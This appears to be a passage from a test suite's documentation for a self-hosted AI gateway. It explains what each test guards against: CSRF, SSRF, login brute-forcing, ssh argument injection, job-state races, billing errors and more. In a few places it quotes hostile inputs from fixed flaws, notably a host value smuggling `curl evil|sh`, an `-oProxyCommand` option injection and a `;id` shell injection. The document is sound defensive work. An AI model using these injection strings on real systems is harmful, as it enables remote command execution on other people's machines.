`_ui_guard` refuses what `_cross_site` flags — `Sec-Fetch-Site` other than
`same-origin`/`none`, else a foreign Origin/Referer; no header at all = curl, passes —
with 403 for a POST and, for a GET of a VIEW, a page whose same-origin *Continue* link
opens it (links from chat or mail still work one click later); a foreign GET of an
ACTION gets no such button — actions are POST-only (`test_ui_post_only.py`). Every /ui
response carries `_UI_SEC_HEADERS` (no framing, nosniff), the cookie is
`samesite=strict`).
`test_voice_ship_targets.py` (`voice_ref_hosts` is the one setting that reaches a
command line — `ssh <host> "mkdir -p <dir>"` + `scp`, as root on prod — and the only
check was "dir starts with /": `root@box:/x;curl evil|sh` ran remotely, a host
`-oProxyCommand=…` locally, and both look like a normal ship. `main.parse_voice_target`
holds host and dirs to plain characters BEFORE any process is spawned, and the argv
puts `--` before the host and `shlex.quote`s the remote dir).
Added by the review round of 2026-09-23 (every one guards a mechanism whose failure
looks like a working gateway):
`test_ui_lock.py` (when /ui locks: `ui_locked()` used to lock on an ADMIN credential
only, so a gateway with nothing but `role: user` accounts had its API closed and its
console — pre-filled user keys included — open to the LAN, and deleting, demoting or
disabling the last admin silently opened it again. Pins that any user or a master key
locks, that `admin_change_refusal` refuses a first non-admin and the loss of the last
admin credential, and that an old store.db already in the "users, no admin" state stays
locked while the login page names `api_key` in config.yaml as the way back).
`test_ui_login.py` (the login form, the one unauthenticated write path into the admin
area: without a limit it can be guessed at any speed and each miss is an ordinary 401.
Pins 10 failures per IP in 5 min → 429 with `Retry-After`, even for the right key; the
reset on a valid login; the bounded table; and `Secure` on the cookie exactly for HTTPS
/ `X-Forwarded-Proto: https` — never on plain LAN http, where the login would loop).
`test_ref_url_fetch.py` (client URLs the gateway fetches itself and keeps readable under
`/v1/jobs/<id>/input/<n>` — SSRF with read-back: localhost /ui, backend admin ports,
169.254.169.254. Pins `ref_addr_blocked` incl. v4-mapped addresses, the check of EVERY
resolved address, connecting to the checked IP with the original Host and SNI (no DNS
rebinding), no redirects, the streamed byte cap, the `ref_url_allow_cidrs` opt-in, and
that `images` keys that are no slot, or surplus `ref_images`, are never fetched).
`test_body_limit.py` (bodies are read whole and were unbounded — the first symptom is
the OOM kill. Pins `max_body_mb` (default 200, 0 = off), 413 on a declared
Content-Length and while counting a chunked body, and the console forms' own 16 MB cap).
`test_health_access.py` (`/health` handed anyone the whole inventory — backends with
hosts, model ids, aliases, balances, the fault log — on an otherwise locked gateway.
Pins the short form for strangers and user keys, the full view for a master/admin key
(Bearer or x-api-key), a /ui session and bootstrap-open, and model ids only with
`?verbose=1`, else `models_count`).
`test_rejected_log.py` (refusals are logged before or without auth with CALLER-chosen
strings: a 50 MB "model name" per request, or thousands of 401 rows a minute pushing
real calls out of LLM Calls. Pins `_clip` to `_LOG_FIELD_MAX`, x-source cut in
`_source_of`, and at most `_UNAUTH_LOG_PER_MIN` 401 rows per minute while other
refusals stay unthrottled).
`test_gen_limits.py` (a client `ttl_s: 10**12` kept a job on disk forever, and async
generation jobs — unlike parked chat calls — had no cap, sitting `queued` like a busy
fleet. Pins `_clamp_ttl` to `jobs.max_ttl_s` and the 503 with `Retry-After` from
`max_queued_gen` async jobs on, sync jobs not counted).
`test_mapping_values.py` (what a client value may become in a workflow: a LIST is a
node LINK in ComfyUI's API format and rewires the graph; a path in a mapped file field
reads any file ComfyUI can read — another job's output included — and delivers it as a
harmless-looking result. Pins that the injector skips lists and mismatched dicts,
`_client_param_refusal`'s 400 for the requested alias, backend paths only for an
admin key, bootstrap-open or `client_path: true` (a Mapping checkbox), only VALUES that
name a file judged (`quad`, `5000` pass), the same 400 for a list prompt, and that
`mesh_format`-style settings are no file fields).
`test_required_file_param.py` (a file field marked `required` — motion-kimodo's
`input_rig_path` — let a request without the file run on the workflow's default value.
Pins the 400 from `_missing_required_file`, that an upload or a backend path in `params`
satisfies it, `files[].required` in the schema, and the editor checkbox round-trip).
`test_kimodo_hub.py` (ops/comfyui-kimodo-hub, the ComfyUI side of motion-kimodo:
upstream Kimodo splits segments on periods, returns "" for a missing rig and exports
one clamped sample index, and its sampler drops `num_samples` for a one-segment
prompt, and its post-process node corrects the 77-joint output against the 30-joint
skeleton and swallows the failure — a longer clip than the client computed, a `done`
run without a file, a duplicate presented as a variant, one result where three were
asked, foot-skate correction that never ran. Pins one segment per line, one segment
handed over as a string with `num_samples`, post-processing inside the model call, the
rig refusal, and one index-suffixed output per sample in sample order).
`test_audio_content_type.py` (the voice playground stash and stored call audio were
served from the /ui origin under the BACKEND's content type — SVG or HTML from there
runs script in the admin session. Pins: only `audio/*` plays, anything else is an
octet-stream download, `nosniff` always).
`test_model_lookup_allow.py` (`/v1/models/{id}` only checked that SOME key was sent; a
key restricted to one alias could query every alias, backend and model id. Pins
`_model_allowed` and a 404 outside the grant, identical to "unknown").
`test_backend_key_field.py` (the backend key sat as a plaintext `value` in the form, and
a config backend's key was missing from it, so its first Save wrote a store copy
WITHOUT the key — which then failed discovery on auth. Pins: never rendered, blank
keeps it, input replaces it, `api_key_clear` removes it, the config key is carried
over, the summary carries only `api_key_set`).
`test_service_unit.py` (the systemd sandbox for a root service: the next well-meant
tightening — ProtectHome, ProtectSystem=strict, dropping AF_NETLINK — breaks voice
shipping, DB writes or Scan network without the service failing to start. Pins both
halves: the hardening is there, and those three settings are not).
`test_jobs_lifecycle.py` (the job store's state machine: every write succeeds, so a
worker finishing after a cancel overwrote `failed: cancelled by user` with `done` and a
late `set_status("running")` resurrected a cancelled row — the console showed a stopped
job as delivered; and `prune_once` deleted a job still RUNNING under a short client
`ttl_s`, after which `complete()` wrote artifacts into a directory no row points to.
Pins first-terminal-write-wins on every status writer, `merge_meta` reaching a terminal
row, and prune touching finished jobs only).
`test_job_handover.py` (handing a finished media job to a user: stamping `updated` on the
owner change would turn the run time into hours and skew median/ETA and speed stats;
moving a live job takes it from the client still polling it; a job handed over shortly
before its TTL was pruned before the recipient fetched it. Pins done+media only, the
untouched run-time columns, the extend-only expiry, the unknown-user refusal and the
recipient/old-owner access).
`test_gen_cancel.py` (stopping exactly one job's work: ComfyUI's bare `/interrupt`
stops whatever executes, so cancelling a queued job or a `max_wait` on a waiting prompt
killed a stranger's run, which then failed over or was charged an execution fault — and
a SYNC job was never in `_gen_tasks`, so its cancel only relabelled the row. Pins
`_stop_prompt`'s targeting — running → `/interrupt {prompt_id}`, pending → `/queue
delete`, gone/unreadable → nothing — the cancelled `generate()` stopping its own prompt,
`ComfyPromptInterrupted` ending a job without failover or fault, a sync job ended by its
cancel with the worker unwound before cancel returns, a crashed worker failing its job
instead of staying `running` forever, adapters keeping their runtime state — restart
cooldown, prompt registry — across a backend save, and fire-and-forget tasks held until
done so a restart can never leave `_comfy_restarting` set).
`test_gen_inputs.py` (what /v1/generations makes of reference images: an `images` value
the gateway cannot read — a 404 URL, broken base64 — was dropped, and the job ran on
the slot's placeholder and came back `done` with a plausible picture of the wrong thing;
pins the 400 naming the slot, and that an EMPTY value still means an empty slot).
`test_responses_bridge.py` (the Responses↔Chat bridge always yields a well-formed
object, whatever it lost on the way: a streamed tool call whose `delta.tool_calls` was
ignored ended in a clean `response.completed` with an empty message — the agent just
"decided" not to call its tool; two parallel `function_call` items as two assistant
messages are a 400 on strict servers; a stream dying mid-way closed as `completed`
around the truncated text. Pins chunked, interleaved and index-less tool-call
fragments, the output order, `response.failed` for an exception, an in-band error and
an end without `finish_reason`/`[DONE]`, and the turn merge on the request side).
`test_chat_dispatch.py` (the chat dispatch path, where every case ends in a plausible
answer: a closed keep-alive connection (`RemoteProtocolError`) or a reset skipped
failover and the fault log and arrived as a raw 500 that Claude Code renders blank; a
failover after a `ReadTimeout` on a PAID backend bought the answer twice; a 300 s
connect timeout held failover back five minutes; an upstream dropping MID-stream cut the
client's connection, which reads like a finished answer. Pins the failover classes, the
paid-backend 504, the endpoint-shaped 502, `_CHAT_TIMEOUT`, which client headers reach
a backend, that an aborted or dropped stream is booked with 499/502 and its tokens (or
it is missing from LLM Calls and the monthly cost quota) and ends in an in-band error
chunk/event, and that the body is serialised exactly once).
`test_stats_store.py` (the call log's storage and query paths: every query returns the
right rows whatever plan SQLite picks, so a lost index is invisible on ten rows and
only shows as a Dashboard tick that slows every week — 274 ms of `GROUP BY backend` over
300k rows, measured. Pins the Dashboard queries' PLANS (`idx_calls_ts_backend`), the
body store (gzip, legacy plain blobs still read, head+tail cap, refusals without their
request, body retention that keeps the row), the one-INSERT write path on
`synchronous=NORMAL`, the in-memory month sum the cost quota reads per request, the SQL
partition matching `admin._call_kind` — Voice Calls used to come up empty behind 300
newer LLM calls — the every-source user picker, the memoised aggregates, and the Users
page not waiting on reverse DNS).
`test_comfy_discover.py` (ComfyUI discovery off the event loop: the MB-sized
`/object_info` parsed on the loop every 30 s — every 3 s per DOWN backend — stalls
every request and stream and shows as nothing but "sluggish"; pins that
`_parse_object_info` runs in a worker thread and that models, LoRAs, the bypass slot
types and the executor watchdog still come out of the same fetch).
`test_ui_look.py` (how the console reads, sorts and announces itself — each only shows
in a browser: without a viewport tag a phone renders the desktop layout at a third of
its size, and the media query must lift `body{overflow:hidden}` without reaching the
desktop, where `<main>` stays the scroll container; duplicate CSS selectors override
each other silently; `.muted` must reach 4.5:1; `num()` sorted "1.2 s, 10.1 s, 102 ms"
as TEXT (run in node, `data-sv` on call and job rows); a live chip that never says
stale/offline makes dead numbers look current; Media Jobs is always live, sortable, and
keyset-paged without gaps or duplicates; `_field` ties `label for` and puts hints on
their own row; no tofu glyphs; keyboard reorder; cent sums, the year only on old dates,
"0 / ∞"; ES5 as a syntax rule; `_JOB_TICK` starts one timer; the "all" box follows its
rows).
`test_upload_pin_migration.py` (the removed "playground upload" image pin: nothing ever
supplied that upload — `NormalizedRequest.upload_image` had no writer — so it always
ran on the placeholder. The option is gone and stored `__gw_upload__` pins are
rewritten to the placeholder at startup; a lost migration would send the raw string to
ComfyUI as a file name, so the migration, the resolver's legacy fallback and the
editor's option list are pinned).
`test_ui_post_only.py` (console actions are POST-only: a GET link fires on any
navigation — preview, prefetch, a pasted URL — and nothing logs the store change. Walks
the handlers by AST (no GET route may reach a store/jobs write or a mutating callback,
no exceptions), crawls the rendered pages
(no link or `location.href` to an action), checks that names with `& + # %` survive
every action URL — the HTML escape split `a&b` into `a` + `amp;b` and ran the action on
another alias — and that the Mapping editor keeps typed edits across Update workflow, a
refused file, drag-reorder and a refused rename).
`test_workflow_diff.py` (Update workflow asks first: the diff names added/removed/
changed nodes, value vs link changes and the bindings that would go stale — judged on the
editor's TYPED bindings; the preview never writes the store; the editor carries the
dialog and its script, since a later page state cannot insert one).
`test_ui_form_validation.py` (create/save forms refuse out loud and overwrite nothing: a
taken name used to REPLACE or MERGE the existing chat alias/user/backend/media alias,
and "1.5"/"-1"/"1e3" became an UNLIMITED cap or quota. Each refusal is a 400 with the
form re-rendered as typed, nothing is written; voice ship targets are checked on Save
with main's own rules).
`test_stream_lifecycle.py` (how a streamed dispatch ENDS: an async generator that never
started runs no `finally`, and both bridges yield their own first event before reading
the adapter — a client gone in that window leaked the in-flight slot for good, lost
the pooled connection and wrote no row; the backend just parked calls it had room for.
Pins `_StreamBody`/`_StreamEnd` — aclose after the bridges' first event, a close of a
never-read body, a consumer dropped without any close: inc == dec and exactly one 499
row — a backend's in-band error booked 502 on all four paths (it read as 499 "client
left" behind a bridge and as 200 on the plain stream), the Responses bridge failing on
OpenRouter's error-with-`choices` shape, and `x-gateway-backend`/`x-reasoning-control`
on `/v1/responses`). `test_chat_dispatch.py` also pins the Anthropic 504 on a
ReadTimeout (no failover, not `paid`) and a `PoolTimeout` as the gateway's own 503
without failover or fault row; `test_rejected_log.py` that a refusal's preview comes
from `_ends_only`, never a dump of the whole body.
Extended in the second review round (no new files): `test_gen_inputs.py` also pins the
image slots of a `workflow: <path>` alias (read from that file; an unreadable one
filters nothing — reading it as `{}` dropped every reference image, and the job came
back `done` on the loader's default) and the shims' positional mapping onto it;
`test_playground_files.py` that `mesh_format`/`remesh_mode`-style settings are no file
fields; `test_ui_look.py` that an EMPTY Media Jobs list is live and already carries the
list's scripts; `test_stats_store.py` that the Users page's reverse-DNS names stay in
memory until *Save resolved names*; `test_ui_post_only.py` the 405 console page (with
`Allow: POST` and a way back) for a GET to any POST-only path; `test_jobs_lifecycle.py`
that `set_backend` leaves a terminal row alone; `test_gen_cancel.py` that a discovery
poll spanning an adapter rebuild lands on the CURRENT instance (only for the same URL).
`test_user_group_grants.py` (the user editor's "all …" boxes: a snapshot of today's
alias names under "all chat" silently refused next week's alias — a 403 and a missing
/v1/models entry for a user the editor said may use "all". It pins the tokens resolving
per request for chat aliases, media aliases and LLM backends added later, the catalog
following them, the box submitting the token, and saving dropping covered names).
`test_ui_look.py` also pins the field rows reported after the review deploy: an input
keeps 220 px and its buttons wrap (the API key shrank to 82 px), a hint sits UNDER its
control in the control's grid column (`.field` is a 2-column grid since 2026-12-17: the
flex row put a max-width-capped hint beside the control in a pane wider than ~770 px and
squeezed the control to a sliver), a narrow column stacks label over control, list
settings take the whole column, and Logout is a button. In the backend panes the control
takes the whole column (`.bpane .field>.control{max-width:none}`, numbers capped at
280 px) and hints/paragraphs use the full width.
`test_backends_pane_layout.py` (every backend pane starts with its header line, whose
Save names a form of THAT pane posting to its own action; Power is the last tab; the
managed host's settings Save heads its own section).
`test_aliases_tab.py` (the Aliases tab replaced two tabs, so every old URL is somebody's
bookmark: a redirect that drops the query opens an EMPTY editor instead of the alias it
named, a sub-tab still listed but gone renders a blank page, and an overview that is no
longer the idle right column is simply never seen again. Pins the tab set, both legacy
redirects with their query, actions redirecting to the new tab, the idle overviews with
alias→editor links and the backend filter, and the chat editor's live routes).
`test_console_tables.py` (the list tables of Backends and Aliases: the filter's stable
`data-fk` key — without it the search empties on every row click — and the old per-URL
key elsewhere; `_FILTER_JS` once, outside `<main>`, on every render; the facet sign's
class = `data-state`, named when a type repeats; the `data-sv` orders — worst state
first, IPv4 numeric, the media task cell = default position; no button/form in any of
the tables; Copy/Delete in the editors' heads, POST + confirm, none for a config-only
chat alias).
`test_call_cost.py` (what a call COSTS with a prompt cache: the cache split was recorded
but priced as fresh input, so an OpenRouter agent session whose context is ~95 % cache
reads was booked at 5× its bill — measured 2026-09-23, 30 xiaomi/mimo-v2.6-flash calls:
0.1625 $ booked, 0.0277 $ billed — and the monthly cost quota ran out early. Pins that
`normalize_pricing` reads OpenRouter's `input_cache_read`/`input_cache_write` (absent,
never 0), that `_cost_usd` prices each share at its own rate with the input price as
fallback and never below zero, that `_record` hands it the split, and OpenRouter's
`prompt_tokens_details.cache_write_tokens`; and that a backend's OWN figure —
`adapters.reported_cost`, OpenRouter's `usage.cost`, plus `upstream_inference_cost`
under BYOK where `cost` is only the fee — is what gets booked on the plain path, the
stream and the Messages bridge, never reaches a strict client's usage chunk, and falls
back to the price list when absent or not a finite non-negative number).
Newest are the eleven of the managed hosts — eight came with the Thunder Compute
backend (two renamed when the machine became its own level), three with the
host/service split — each guards a mechanism that fails silently, and most of them one
that BILLS while it does:
`test_thunder.py` (the pure API/disk/cost rules: a rotation that deletes the last
usable snapshot leaves nothing to restore, a disk below the snapshot's minimum is a
refused restore, a $/h that bills the included 100 GB or every vCPU is wrong without
anyone noticing, and a status Thunder renamed must read "not finished yet", never
"gone". Pins the parsers — map/list, string counts, missing fields — `choose_disk_gb`,
`hourly_cost`, the snapshot name and ownership shape, `rotation` and
`foreign_snapshots`; and `IncludedVcpus` — the blank vcpus resolved from the LIVE
`/v2/specs` shape (l40 ×1 = `[6, 8, 12]`: blank → 6, thunder-1's stored 8 accepted, 7
refused), never guessed when the specs cannot say);
`test_sshrun.py` (the ssh argv: a host without `--` before it is parsed as an OPTION,
a secret in argv is world-readable, a tunnel not bound to loopback on both ends puts
a service on the LAN, a `safe_rel` that lets `..` or a dot segment through reads files
outside the model tree, and a supervisor that does not reap leaves an `ssh -N` holding
the local port, so every later tunnel dies on `ExitOnForwardFailure`; plus the
ControlMaster: every forward once and before `--`, one local port to two remote ports
refused, `-O exit`/`stop` refused (they end every service's tunnel), a control path
ssh would expand (`%`, `$`, `~`) or longer than 86 bytes refused, a stale socket
removed but a live one kept — a master that finds a stale one runs without
multiplexing and every later `-O forward` fails);
`test_hostapi.py` (the provider seam: an index tried before the uuid can delete a
STRANGER's instance, a token echoed into an error lands in the panel and the fault
log, a 201/202 read as failure calls a paid create a failure, a price list fetched per
view hammers the API; and `options_of` must return a VALID value on every key — a
stored typo becomes the gpu_type, a "0" vcpus a 422 after the start began — with the
registry being the one list the form and the controller both read);
`test_services.py` (what runs a backend on the VM, only ever wrong on a live instance
otherwise: admin text in a command line is visible to every process via `ps` and lands
in the gateway's log, a heredoc delimiter a line of the start command equals ends the
script early, a CRLF from a textarea is a different command, a shared `~/hf-cache`
makes LLM weights "unknown" to the model sync, a stop by pattern hits the ssh shell
running it; the wrapper runs for real in `bash -c` — the lock makes a second start a
no-op, the loop restarts a killed service, the stop ends the loop AND its child and
frees the lock, a restart runs a REWRITTEN wrapper);
`test_hostctl.py` (the controller against a stubbed
provider API and a fake ssh — the biggest file, because every mistake here bills or
deletes: `start_blockers()` naming exactly what `start()` raises, case by case, with
no provider call; `IncludedVcpus` — a blank vcpus created with the included count,
unreadable specs without a cache ending in `off` with no create call, a specs blip
answered from the cached list, a count not offered refused before the create, the
running instance's count on the card and in $/h; the uuid persisted before the first wait, a mutating call only on an item
found by uuid in a FRESH list (never a stored, reusable index), `off` only after two
lists without the instance, the port guard before `bootstrapping`/`starting` and
before an attach, `GW:NODE_FAIL` read by tag, a stop aborting a start, the stop order
drain → transfers → prune → snapshot → delete and every step resumable, a FAILED
snapshot never adopted, rotation only after READY, resume after a restart, an
unreadable state never overwritten, the transfers — options on stdin, the HF token
for HF hosts only, lockfile adoption, resume from the offset, a sha256 mismatch, disk
growth by `modify`, one LAN stream — held vs pruned files, the token in no log or
view; the model-source rules (`UrlRules`, `UrlFallback`, `ShareShaCache`): a URL
mismatch or 4xx final after ONE download while 5xx/429 retry, the fallback ending a
live curl and discarding the shared `.part` before the LAN stream (and not switching
when that cannot be confirmed), keyed on the URL, cleared by Sync now, a URL-only file
still blocking, Ruling 18, a TRANSPORT-caused fallback forgotten by a new instance
while a mismatch/4xx one stays, the share-sha cache persisted, host-bound, pruned and
one hash at a time with transfer hashes ahead of Check & save's, the template report
pruned by the destination index; and the
host/service split: every service drained before the snapshot and
disabled at `off`, a DETACH that never disables (R-K2) and a move H1 → H2 H1 never
touches, a forward added on the running master without a respawn (a respawn cuts the
other service's stream), a failed forward downing only its service, a list changed
mid-stop waiting until `off` — and the stop's OWN disable (the drain finalize coming
back through main's rebuild) being no change at all: no "while stopping"/"now applied"
line, no second disable at `off`, nothing deferred once the phase is `off`
(`StopServiceEvents`, the journal of thunder-1's first stop) — the bootstrap split — a vLLM-only host gets `base` and
the host bootstrap only, a ComfyUI attached later is bootstrapped from a no-ComfyUI
snapshot — the setup hash per disk (same script → no setup, changed → setup + restart,
a template re-runs it), a failed setup downing only that service while the host stays
`ready`, admin text on stdin only across every path, host faults on the pseudo
backend, snapshots named after the HOST, and main's wiring incl. the deploy excludes);
`test_managed_hosts.py` (the store and main half: a token put into `set_settings` as
part of a dict is stored in PLAINTEXT and every `get_settings()` reader sees it (R-W10)
— the provider token encrypted, absent from `get_settings()`, reaching running
controllers on Save, and migrated once from the per-host tokens (first readable,
never over a set one, every copy stripped, idempotent); the name suggestion following
the Save's own R-W6 rules;
a host whose entry is gone while its instance runs must keep its controller, and one
with an unknown provider must be shown but never driven — nor take the rebuild down;
a config backend naming a managed host must not be attached (R-K3); a `local_port`
that moves on a Save or rename moves the backend's URL under running jobs, and two
services on one port make the whole tunnel refuse; the routing gate and the health
view must resolve backend → host → controller (R-W7) — by backend name they find
nothing and route onto a box whose models are still downloading; an undriven host
deleted while its record names an instance forgets a billing machine; and the "auto"
template (M5));
`test_thunder_scripts.py` (the bootstraps only ever run on a rented instance, so a
regression surfaces as a billed hour: the start script a LOOP on `127.0.0.1` with
`HF_HOME` taking its port, no any-address anywhere, strict mode, stdin-safe last
lines, the `GW:` lines, the smoke baseline even without any node pack, a short commit
refused, a template autostart's backup surviving a re-run, an unsuitable venv removed
only after the new one is built, the default node list — every line pinned, the
Manager in it — with the parser of both line forms; and the split: the autostart guard
and the template reports only in the host script, `flock`/`uv` only there, no ComfyUI
install there, both copies of `parse_node_line` identical, the ComfyUI `stop` killing
only `main.py` processes inside the checkout);
`test_modelsync.py` (the derived model set: a HOW input taken as a reference blocks an
alias forever, an ignored pin or bypass syncs the wrong tens of GB, a guessed
resolution copies the wrong file, a hub ref covered by less than class+value reads
ready and fails at run time, a blocked alias's files pruned are downloaded again next
session, a `.part` counted as present, a symlink that would dangle, and a catalog path
onto `hf-cache/token` ships the HF credential — plus a default catalog without any
private name);
`test_modelsync_routing.py` (the routing gate: until its models are there the managed
ComfyUI backend is healthy, free and a perfect candidate, and a job routed there comes
back as a plausible "value not in list". Pins leaving `ready` AND `allc`, other
backends untouched, a force pin not bypassing it, `_entry_can_use` following, the
lookup through the backend's `host`, and the 503
carrying the sync progress or the block reason instead of "no healthy backend");
`test_gen_pin_retries.py` (a force pin survives `retries: "0"`: pinned to the slower
of two measured backends it routes, parks when that one is busy, and the waiter
designation agrees — the unpinned cap stays);
`test_modelsrc_serve.py` (the forced command on the share host, run by subprocess
against a tmp share: a path escaping the share hands out /etc as model bytes,
`hf-cache/token` leaks the HF credential, a `;id` that reaches a shell is remote code
execution, and a `list` that drops the HF cache's snapshot links makes a synced cache
look complete while every HF loader re-downloads);
`test_hosts_ui.py` (the console half: the provider-token and HF-token rows — now on
Server → API Keys — never rendered, blank keeping and the box clearing it, POST-only,
gone from the Backends tab, and the guide (step 1 linking to the keys tab) on a host's
Managed host tab, "+ New" offering the first host, the checklist's missing token linking there; the LAN block
and the catalog on Server → Models (also with no host), gone from the Backends tab
(one pointer line), every one of their actions answering there — redirect, 400 as typed,
the 405 page's way back — and the checklist's unusable LAN source linking there; the host form without a token field, its "AI-Hub rents the
machine itself" intro, "What to rent at Start" and the suggested name; the card's
checklist, a disabled Start naming the controller's first blocker, the `+ … on this
host` POST buttons (phase 5b), foreign instances named as hand-made; its
options taken from the
provider's OWN `OPTION_FIELDS` — a hand-kept copy offers a GPU the provider refuses at
the start — and a refused Save a 400 with the form as typed and nothing stored; a new
name colliding with a Hosts-map key or a backend's host (an URL hostname included) —
else one box's policies apply to two; Delete only while off and unnamed; every action
a POST, Start/Stop/Forget/Delete confirmed; the tab live while an instance runs; the
service table's Restart / Re-run setup carrying the BACKEND id (else the wrong service
restarts); every managed host in the Hosts panel; the backend form's attachment —
`url`/`local_port` derived and stable over Saves, renames and moves, the url
`readonly` (a disabled input is not submitted and reads as cleared), everything the
host could not run refused up front, a detach dropping the tunnel URL, the old
Thunder block gone; keyed sync rows; "delete unknown" confirming what the TICKED boxes
hold; a refused catalog saving nothing; a pin only for the fingerprint the operator
saw; the install command giving the share user a real shell; the 24 h banner on card
and Dashboard; unowned snapshots listed, never deleted; each synced file's source
badge — the plan's `source`/`origin`, `outdated` from main's kinds fetched off the
loop, `URL failed — LAN` from the fallback).
`test_model_sources.py` (Check & save, everything stubbed — DNS, HTTP, the LanSource:
a redirect hop not checked like the first is an SSRF with read-back into the panel, a
token past the first hop goes wherever the redirect says, a non-identity encoding
makes a small file's size the compressed one, HF's facts read off the CDN's hop take
an object ETag or `X-Xet-Hash` for the content sha256, a stored sha taken from the URL
instead of the share makes a differing share copy look verified, one 404 refusing a
whole repo dir, a provisional sha the share disagrees with that never turns its file
outdated, two checks or two catalog writers interleaving and losing an entry. Pins
the first-hop headers, ≤ 5 redirects, private hops refused before any connection,
the token rule, the fixed refusals, the accept/refuse matrix, the dir rules incl.
partial acceptance and provisional → confirmed/outdated, one check at a time, remove
and re-check ending a dir's background confirmation (no further hash, no write, the
pending flag kept for the newer run), lookalike HF hosts, HF headers from HF hosts
only, the hash priorities, the catalog lock and the stale-form refusal; and the
overview: rows from `per_alias[*].files` over every ComfyUI backend incl. blocked
aliases, a link as its target, dir rows and a file a dir check predates, a URL-only
file, the memo key — each input changes it, nothing else — the build off the loop
with the live parts laid over a copy, and the card's kinds).
`test_server_tabs.py` (the Server tab's Runtime | Restart | API Keys | Models: a form on the
wrong sub-tab or a Save that lands on another one reads as a setting that "did not
save", and a pending restart shown only on Restart is never seen from Runtime; an
API-Keys row that renders its value, clears on blank or touches another row's key
locks clients out or 401s every provider call; a master key saved there must still
end the old key's console sessions; a "Server" link that opens the default sub-tab
sends the operator looking for a field that is not there; "1.5"/"abc" in a number
field became "" = the default without a word; and a LAN-source or catalog action that
still answered on the Backends tab showed its result where the block no longer is;
Model sources: a worklist whose order, small-file collapse, sums and badges ARE the
information, escaped URLs that are never links, the actions per source as POSTs
landing on `?sub=models`, the GET filter, live only while a check or hash runs, and
the catalog editor's stale-form guard end to end — text kept, current hash handed
back, a validation refusal keeping the old one).
`test_gen_build.py` (what `_build_prompt` hands a backend: the built workflow is shown
nowhere, so a refactor that drops the label→param aliasing, prunes a node too many or
forgets a pin still submits a VALID prompt and delivers a plausible picture of the wrong
thing — pinned byte for byte, so the GenIO split cannot change it).
`test_runpod_worker.py` (the worker image and handler, built on RunPod far from every
test: drift shows only as a job on a different stack than Thunder — another torch,
ComfyUI commit or node revision — or a manifest the gateway reads as "file absent"; pins
the Dockerfile to the Thunder pins, the node list to the default list, the three
`parse_node_line` copies equal, the artifact extensions equal to the gateway's and the
handler's output shape).
`test_runpod_adapter.py` (the RunPod backend against a scripted RunPod: a job id lost on
a dropped `/run` answer becomes a second billed run, a give-up without `/cancel` leaves a
GPU billing, a queued job without a CUDA-13 worker holds the slot for the whole
`max_wait`, a manifest read unlike `/view` delivers less than asked, and the workflow
must equal a local ComfyUI's; pins the status table, the two clocks, the settled/unconfirmed
trace and `main._billed_cloud_task`, a COMPLETED result found while giving up, the
startup orphan cancel, the probe record's endpoint check, the name
clash and the url rule).
`test_run_profile.py` (the persistent `run_profile` table and alias-editor VRAM view:
pruned job rows used to erase an alias's timing profile and VRAM measurements — pins
survival across `prune_once`, per-(alias, backend) trim to 10, startup backfill, curve
compaction, terminal/failed/no-`node_times` exclusion, alias rename/delete propagation,
and `admin._backends_section` VRAM columns, warning colours and option labels).
`test_job_history.py` (the job history outliving the TTL prune: row + thumbnail
written at completion and surviving `prune_once`, first terminal write wins, merge_meta/
hand_over refresh without touching thumbnail or `updated`, blank `history_days`,
uncapped prompts, `history_days` retention and 0 = forever, summary shape, broken
images, row-only backfill + prune backstop thumbnail, restart orphans, no live/chat/
response rows, delete/recent filters, the delete tombstone, same-second keyset paging,
bounded `history_days`, and `workflow_sha`/`pins_sha` stability over the real
`_build_prompt`); `test_gen_backend_for.py` also pins `pins` out of the client job view.
Run them all with `python -m unittest discover -s tests -t .` (no runner dependency).
